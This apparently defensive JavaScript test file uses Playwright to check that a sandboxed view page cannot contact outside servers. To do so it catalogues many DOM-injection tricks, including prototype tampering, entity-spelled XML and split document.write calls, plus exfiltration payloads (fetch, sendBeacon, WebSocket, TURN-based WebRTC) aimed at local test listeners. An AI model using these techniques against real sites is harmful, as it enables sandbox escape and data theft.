import assert from 'node:assert/strict'
import { createServer } from 'node:http'
import net from 'node:net'
import { test } from 'node:test'
import { chromium, webkit } from 'playwright'
import { pageOf, policy, served } from '../../../apps/core/src/desk/views.ts'

// K4, tried from the inside: a page of a view tries every way we know to reach somebody outside.
// On an iPhone it runs in the engine of Safari. AIBO_PHONE_ENGINE=webkit tries them there.
const { AIBO_PHONE_ENGINE, CHROMIUM_PATH, WEBKIT_PATH } = process.env
const safari = AIBO_PHONE_ENGINE === 'webkit'

const xhtml = `'http://www.w3.org/1999/xhtml'`
const run = (code) =>
  `<div id="here"></div><script>const here=document.getElementById('here');${code}</script>`
const kinds = { iframe: 'HTMLIFrameElement', link: 'HTMLLinkElement' }
const markup = (tag, given) =>
  `<${tag} ${Object.entries(given)
    .map(([name, value]) => `${name}="${value.replaceAll('&', '&amp;').replaceAll('"', '&quot;')}"`)
    .join(' ')}></${tag}>`
/** As a script holds it. The name is in two parts, or it would be found in the page as it is served. */
const text = (value, tag = 'iframe') =>
  JSON.stringify(value)
    .replaceAll('</', '<\\/')
    .replaceAll('<' + tag, `<${tag.slice(0, 2)}" + "${tag.slice(2)}`)
const made = (tag, given, how) =>
  run(`const given=${text(given, tag)},f=${how};Object.assign(f,given);here.append(f)`)
/** All ways to get an element with these attributes into the page. */
const ways = {
  'as it is served': markup,
  'in capitals': (tag, given) => markup(tag.toUpperCase(), given),
  'within a drawing': (tag, given) => `<svg><foreignObject>${markup(tag, given)}</foreignObject></svg>`,
  'within a shadow as it is served': (tag, given) =>
    `<div><template shadowrootmode="open">${markup(tag, given)}</template></div>`,
  'by its name': (tag, given) => made(tag, given, `document.createElement('${tag}')`),
  'with a prefix': (tag, given) => made(tag, given, `document.createElementNS(${xhtml},'h:${tag}')`),
  'as an element of its own': (tag, given) =>
    made(
      tag,
      given,
      `(customElements.define('x-f',class extends ${kinds[tag]}{},{extends:'${tag}'}),new(customElements.get('x-f')))`
    ),
  'in another document': (tag, given) =>
    made(tag, given, `document.implementation.createHTMLDocument('').createElement('${tag}')`),
  'as a document': (tag, given) =>
    made(
      tag,
      given,
      `document.adoptNode(document.implementation.createDocument(${xhtml},'${tag}').documentElement)`
    ),
  'by an attribute that comes first': (tag, given) =>
    run(`const f=document.createElement('${tag}');for(const [name,value] of Object.entries(${text(given, tag)})){
      const a=document.createAttribute(name);f.setAttributeNode(a);a.value=value}here.append(f)`),
  'within a closed shadow': (tag, given) =>
    run(`const f=document.createElement('${tag}');Object.assign(f,${text(given, tag)});
      window.shadow=here.attachShadow({mode:'closed'});shadow.append(f)`),
  'out of a text': (tag, given) => run(`here.innerHTML=${text(markup(tag, given), tag)}`),
  'out of a text next to something': (tag, given) =>
    run(`here.insertAdjacentHTML('afterend',${text(markup(tag, given), tag)})`),
  'out of a text that may do more': (tag, given) =>
    run(
      `here.setHTMLUnsafe(${text(`<p><template shadowrootmode="open">${markup(tag, given)}</template></p>`, tag)})`
    ),
  'out of a range': (tag, given) =>
    run(
      `here.append(document.createRange().createContextualFragment(${text(markup(tag, given), tag)}))`
    ),
  'out of a template': (tag, given) =>
    run(`const t=document.createElement('template');t.innerHTML=${text(markup(tag, given), tag)};
      here.append(document.importNode(t.content,true))`),
  'out of a parser': (tag, given) =>
    run(`const x=new DOMParser().parseFromString(${text(markup(tag, given), tag)},'text/html');
      here.append(...x.head.childNodes,...x.body.childNodes)`),
  'spelled by an entity': (tag, given) =>
    run(`const x=new DOMParser().parseFromString('<!DOCTYPE d [<!ENTITY e "&#60;h:${tag} xmlns:h=\\'http://www.w3.org/1999/xhtml\\'/>">]><d>&e;</d>','text/xml');
      const f=document.adoptNode(x.documentElement.firstChild);Object.assign(f,${text(given, tag)});here.append(f)`),
  'in pieces, one after the other': (tag, given) =>
    run(`const whole=${text(markup(tag, given), tag)},line=here.streamAppendHTMLUnsafe().getWriter();
      line.write(whole.slice(0,4));line.write(whole.slice(4));line.close()`),
  'written in two halves': (tag, given) =>
    run(
      `const whole=${text(markup(tag, given), tag)};document.write(whole.slice(0,4));document.write(whole.slice(4))`
    ),
  'with other tools in place of ours': (tag, given) =>
    run(`const same=(x)=>x;RegExp.prototype[Symbol.replace]=same;RegExp.prototype.exec=()=>null;RegExp.prototype.test=()=>false;
      Object.defineProperty(RegExp.prototype,'flags',{get:()=>''});Object.defineProperty(RegExp.prototype,'global',{get:()=>false});
      String.prototype.replace=function(){return this+''};window.String=same;Reflect.apply=()=>null;
      Function.prototype.apply=()=>null;Function.prototype.call=()=>null;Array.prototype[Symbol.iterator]=function*(){};
      const f=document.createElement('${tag}');Object.assign(f,${text(given, tag)});here.append(f);
      here.insertAdjacentHTML('beforeend',${text(markup(tag, given).repeat(2), tag)})`)
}

/** These can only be tried against the lock itself. */
const tricks = {
  ...ways,
  'by a name that changes': (tag, given) =>
    made(
      tag,
      given,
      `(()=>{let n=0;const next=()=>n++?'${tag}':'p';return document.createElement({toString:next,valueOf:next})})()`
    )
}

const { 'Connection-Allowlist': allowed, ...rest } = served
/** A page without our lock. Only the peer connections of its own window are gone. */
const open = (html) =>
  `<!doctype html><body><script>delete window.RTCPeerConnection;delete window.webkitRTCPeerConnection</script>${html}`
const before = { 'content-security-policy': policy.replace(/; require-trusted-types.*/, '') }

/** Opens pages in a frame, as the phone does, some at a time. */
async function visit(t, pages, whole, headers, look) {
  const browser = safari
    ? await webkit.launch({ executablePath: WEBKIT_PATH })
    : await chromium.launch({ executablePath: CHROMIUM_PATH })
  t.after(() => browser.close())
  const left = Object.entries(pages)
  async function next() {
    for (let one; (one = left.shift());) {
      const [name, html] = one
      const inside = createServer((req, res) => {
        res.setHeader('content-type', 'text/html; charset=utf-8')
        if (req.url === '/') {
          res.setHeader('content-security-policy', "default-src 'self'; frame-src 'self'")
          return res.end(
            '<!doctype html><iframe src="/view" sandbox="allow-scripts allow-forms"></iframe>'
          )
        }
        for (const [key, value] of Object.entries(headers)) res.setHeader(key, value)
        res.end(req.url === '/view' ? whole(html) : '')
      })
      await new Promise((ready) => inside.listen(0, '127.0.0.1', ready))
      const page = await browser.newPage()
      await page.goto('http://127.0.0.1:' + inside.address().port)
      await look(name, page)
      await page.close()
      inside.close()
    }
  }
  await Promise.all(Array.from({ length: 6 }, next))
}

/** The ways on which somebody outside was reached. */
async function reached(t, ways, whole, headers) {
  const out = new Set()
  const pages = {}
  for (const [name, html] of Object.entries({
    // A frame has a window of its own, with the peer connections back.
    ...Object.fromEntries(
      Object.entries(ways).map(([name, way]) => [
        name,
        (_, call) => way('iframe', { srcdoc: `<script>${call}</script>` })
      ])
    ),
    'a frame whose address is a script': (_, call) =>
      run(
        `const f=document.createElement('iframe');f.src='javascript:'+encodeURIComponent(${text(call)});here.append(f)`
      ),
    'its own window': (_, call) => run(call),
    'its own window, opened anew': (_, call) =>
      run(`addEventListener('load',()=>setTimeout(()=>{document.open();document.write(${text(`<script>${call}</script>`)});
        document.close()},50))`),
    'an address that is a script': (_, call) =>
      run(
        `location='javascript:'+encodeURIComponent(JSON.stringify(${text(`<script>${call}</script>`)}))`
      ),
    'going there': (url) => run(`location='${url}?said'`),
    'sent there': (url) => `<meta http-equiv="refresh" content="0;url=${url}?said">`,
    'a new window': (url) => run(`open('${url}')`),
    'fetching, pictures, files': (url) =>
      run(`fetch('${url}').catch(()=>{});navigator.sendBeacon('${url}','x');new Image().src='${url}';
        for(const rel of ['stylesheet','preload','prefetch','modulepreload','preconnect','icon']){
        const l=document.createElement('link');l.rel=rel;l.as='image';l.href='${url}';here.append(l)}
        try{new WebSocket('${url.replace('http', 'ws')}')}catch{};try{new EventSource('${url}')}catch{}`)
  })) {
    const outside = net.createServer((line) => {
      out.add(name)
      line.on('error', () => {})
      line.destroy()
    })
    await new Promise((ready) => outside.listen(0, '127.0.0.1', ready))
    t.after(() => outside.close())
    const { port } = outside.address()
    pages[name] = html(
      `http://127.0.0.1:${port}/`,
      `const p=new RTCPeerConnection({iceServers:[{urls:'turn:127.0.0.1:${port}?transport=tcp',username:'u',credential:'x'}]});p.createDataChannel('a');p.createOffer().then(o=>p.setLocalDescription(o))`
    )
  }
  await visit(t, pages, whole, headers, (_, page) => page.waitForTimeout(900))
  return Object.keys(pages).filter((name) => out.has(name))
}
// What a browser calls safe leaves out frames, but not links.
const safe = `{sanitizer:{elements:['link'],attributes:['rel','href']}}`
const safely = {
  'out of a text that is checked': (tag, given) =>
    run(`here.setHTML(${text(markup(tag, given), tag)},${safe})`),
  'out of a text that is checked, behind a word': (tag, given) =>
    run(`here.append('word');here.firstChild.afterHTML(${text(markup(tag, given), tag)},${safe})`)
}
/** The ways on which a link came to stand in the page. */
async function linked(t, ways, whole, headers) {
  const given = { rel: 'dns-prefetch', href: 'https://said.example.invalid/' }
  const pages = Object.fromEntries(Object.entries(ways).map(([name, way]) => [name, way('link', given)]))
  const found = new Set()
  await visit(t, pages, whole, headers, async (name, page) => {
    const [, view] = page.frames()
    await view.waitForLoadState()
    const some = await view.evaluate(() => {
      const within = (root) =>
        !!root &&
        (!!root.querySelector('link') ||
          [...root.querySelectorAll('*')].some((e) => within(e.shadowRoot)))
      return within(document) || within(window.shadow)
    })
    if (some) found.add(name)
  })
  return Object.keys(pages).filter((name) => found.has(name))
}
/** Safari has no elements of one's own that extend a frame or a link, and nothing that takes pieces. */
const known = Object.keys(ways).filter(
  (name) => !safari || !['as an element of its own', 'in pieces, one after the other'].includes(name)
)

test('K4: nothing leaves a view, whichever way its page tries', async (t) => {
  // Without the lock all these ways are open, so the test can hear. Safari connects for a mere link.
  assert.deepEqual(await reached(t, ways, open, before), [
    ...known,
    safari ? 'fetching, pictures, files' : 'a frame whose address is a script'
  ])
  assert.deepEqual(await reached(t, tricks, (html) => pageOf(html, 'key'), served), [])
})
test('K4: nor where the browser does not know the header for allowed connections', async (t) => {
  assert.deepEqual(await reached(t, tricks, (html) => pageOf(html, 'key'), rest), [])
  // A link has a name looked up, which no server on this computer would hear.
  assert.deepEqual(await linked(t, { ...ways, ...safely }, open, before), [
    ...known,
    ...(safari ? [] : Object.keys(safely))
  ])
  assert.deepEqual(await linked(t, { ...tricks, ...safely }, (html) => pageOf(html, 'key'), rest), [])
})
test('K4: that header is enough by itself where the browser knows it', { skip: safari }, async (t) => {
  assert.deepEqual(await reached(t, ways, open, { ...before, 'Connection-Allowlist': allowed }), [])
})
test('K4: a browser that learns another way to make elements is noticed', async (t) => {
  let found
  await visit(
    t,
    { page: '' },
    (html) => pageOf(html, 'key'),
    rest,
    async (_, page) => {
      found = await page.frames()[1].evaluate(() => {
        const found = {}
        for (const name of Object.getOwnPropertyNames(window)) {
          let one
          try {
            one = window[name]
          } catch {}
          if (typeof one !== 'function') continue
          for (const [kind, on] of [
            ['static ' + name, one],
            [name, one.prototype]
          ])
            for (const what of on ? Object.getOwnPropertyNames(on) : [])
              if (
                /HTML|^writeln$|^createElement|^createDocument$|ContextualFragment|parseFromString/.test(
                  what
                )
              )
                (found[kind] ??= []).push(what)
          found[name]?.sort()
        }
        return found
      })
    }
  )
  // These pass the bridge or are looked after in alone.ts. What is new here belongs there as well.
  assert.deepEqual(found, {
    Document: ['createElement', 'createElementNS', 'writeln'],
    DOMImplementation: ['createDocument', 'createHTMLDocument'],
    DOMParser: ['parseFromString'],
    Element: ['getHTML', 'innerHTML', 'insertAdjacentHTML', 'outerHTML'],
    Range: ['createContextualFragment'],
    ShadowRoot: ['getHTML', 'innerHTML'],
    ...(safari && { TextTrackCue: ['getCueAsHTML'] }),
    TrustedTypePolicy: ['createHTML'],
    TrustedTypePolicyFactory: ['emptyHTML', 'isHTML'],
    VTTCue: ['getCueAsHTML']
  })
})
